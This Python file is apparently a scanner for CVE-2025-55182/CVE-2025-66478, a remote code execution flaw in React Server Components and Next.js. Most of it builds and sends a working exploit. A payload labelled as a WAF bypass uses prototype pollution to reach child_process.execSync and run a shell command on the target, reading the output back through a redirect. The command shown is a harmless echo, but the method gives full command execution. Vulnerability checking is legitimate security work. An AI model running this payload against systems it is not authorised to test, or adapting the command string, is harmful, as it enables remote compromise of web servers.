import requests
from urllib.parse import urlparse

class react2shell:
    def __init__(self):
        pass

    def normalize_host(self, host):
        """Add https:// if missing."""
        host = host.strip()
        if not host.startswith(("http://", "https://")):
            host = f"https://{host}"
        return host.rstrip("/")

    def build_safe_payload(self):
        """Build safe check payload."""
        boundary = "----WebKitFormBoundaryx8jO2oVc6SWP3Sad"
        body = (
            f"------{boundary}\r\n"
            f'Content-Disposition: form-data; name="1"\r\n\r\n'
            f"{{}}\r\n"
            f"------{boundary}\r\n"
            f'Content-Disposition: form-data; name="0"\r\n\r\n'
            f'["$1:aa:aa"]\r\n'
            f"------{boundary}--"
        )
        return body, f"multipart/form-data; boundary={boundary}"

    def build_waf_bypass_payload(self):
        """Build WAF bypass payload."""
        boundary = "----WebKitFormBoundaryx8jO2oVc6SWP3Sad"
        part0 = (
            '{"then":"$1:__proto__:then","status":"resolved_model","reason":-1,'
            '"value":"{\\"then\\":\\"$B1337\\"}","_response":{"_prefix":'
            '"var res=process.mainModule.require(\'child_process\').execSync(\'echo $((41*271))\').toString().trim();;'
            'throw Object.assign(new Error(\'NEXT_REDIRECT\'),{digest: `NEXT_REDIRECT;push;/login?a=${res};307;`});",'
            '"_chunks":"$Q2","_formData":{"get":"$3:\\"$$:constructor:constructor"}}}'
        )
        body = (
            f"------{boundary}\r\n"
            f'Content-Disposition: form-data; name="0"\r\n\r\n{part0}\r\n'
            f"------{boundary}\r\n"
            f'Content-Disposition: form-data; name="1"\r\n\r\n"$@0"\r\n'
            f"------{boundary}\r\n"
            f'Content-Disposition: form-data; name="2"\r\n\r\n[]\r\n'
            f"------{boundary}\r\n"
            f'Content-Disposition: form-data; name="3"\r\n\r\n'
            f'{{"\\"\u0024\u0024":{{}}}}\r\n'
            f"------{boundary}--"
        )
        return body, f"multipart/form-data; boundary={boundary}"

    def is_vulnerable(self, response):
        """Check if response indicates vulnerability."""
        if response.status_code != 500 or 'E{"digest"' not in response.text:
            return False
        
        server = response.headers.get("Server", "").lower()
        has_netlify_vary = "Netlify-Vary" in response.headers
        
        # Not vulnerable if mitigated
        return not (has_netlify_vary or server in ["netlify", "vercel"])

    def check_vulnerability(self, host, timeout=10):
        """Check if host is vulnerable to CVE-2025-55182/CVE-2025-66478."""
        host = self.normalize_host(host)
        
        headers = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
            "Next-Action": "x",
            "X-Nextjs-Request-Id": "b5dce965",
        }
        
        # Try safe payload first
        body, content_type = self.build_safe_payload()
        headers["Content-Type"] = content_type
        
        try:
            response = requests.post(
                host,
                headers=headers,
                data=body.encode('utf-8'),
                timeout=timeout,
                verify=True,
                allow_redirects=False
            )
            
            if self.is_vulnerable(response):
                return [{"Field": "Is vulnerable", "Value": True}]
            
            # Try WAF bypass payload
            body, content_type = self.build_waf_bypass_payload()
            headers["Content-Type"] = content_type
            
            response = requests.post(
                host,
                headers=headers,
                data=body.encode('utf-8'),
                timeout=timeout,
                verify=True,
                allow_redirects=False
            )
            
            return [{
                "Field": "Is Vulnerable",
                "Value": self.is_vulnerable(response)
            }]
            
        except Exception as e:
            return [{"Field": "error", "Value": str(e)}]
